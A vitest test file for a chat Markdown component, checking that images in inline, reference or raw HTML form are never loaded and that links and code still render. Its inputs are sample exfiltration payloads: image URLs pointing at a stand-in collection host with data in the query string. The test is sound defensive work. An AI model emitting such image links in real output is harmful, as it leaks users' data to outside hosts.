import { renderToStaticMarkup } from "react-dom/server";
import { describe, expect, it } from "vitest";

import { Markdown } from "@/components/chat/markdown";

describe("Markdown", () => {
  it("never loads an image, however it's written, and shows its description", () => {
    const html = renderToStaticMarkup(
      <Markdown>
        {`![a chart](https://collect.example/?d=secret)

![][ref]

<img src="https://collect.example/?d=html">

[ref]: https://collect.example/?d=ref`}
      </Markdown>,
    );
    expect(html).not.toMatch(/<(img|picture|source|link)\b/);
    expect(html).toContain("[Image: a chart]");
    expect(html).toContain("[Image: no description]");
  });

  it("still renders links and code", () => {
    const html = renderToStaticMarkup(
      <Markdown>{"[a page](https://example.com/)\n\n`code`"}</Markdown>,
    );
    expect(html).toContain('<a href="https://example.com/">a page</a>');
    expect(html).toContain("<code>code</code>");
  });
});
